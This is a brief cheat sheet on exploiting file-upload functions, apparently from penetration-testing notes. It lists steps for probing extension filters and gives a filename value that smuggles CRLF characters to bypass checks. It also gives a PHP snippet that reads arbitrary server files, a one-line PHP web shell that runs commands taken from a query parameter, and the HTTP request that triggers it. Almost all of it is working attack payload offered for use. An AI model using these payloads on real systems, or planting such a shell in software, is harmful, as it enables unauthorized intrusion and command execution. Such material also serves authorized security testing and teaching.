- Start testing for `.txt` to check how strict the filter actually is.
- If the `.txt` file upload is successful it means the file extension is trusted server side.
- Increase impact by trying to upload a `.html`, `.php`, `.jsp`, `.xml` file.


`filename="malicious.jpg%0d%0a.html"`

Read arbitrary files from the server's filesystem:
```php
<?php echo file_get_contents('/path/to/target/file'); ?>
```
Versatile Web Shell:
```php
<?php echo system($_GET['command']); ?>
```
Pass an arbitrary system command via a query parameter as follows:
```http
GET /example/exploit.php?command=id HTTP/1.1
```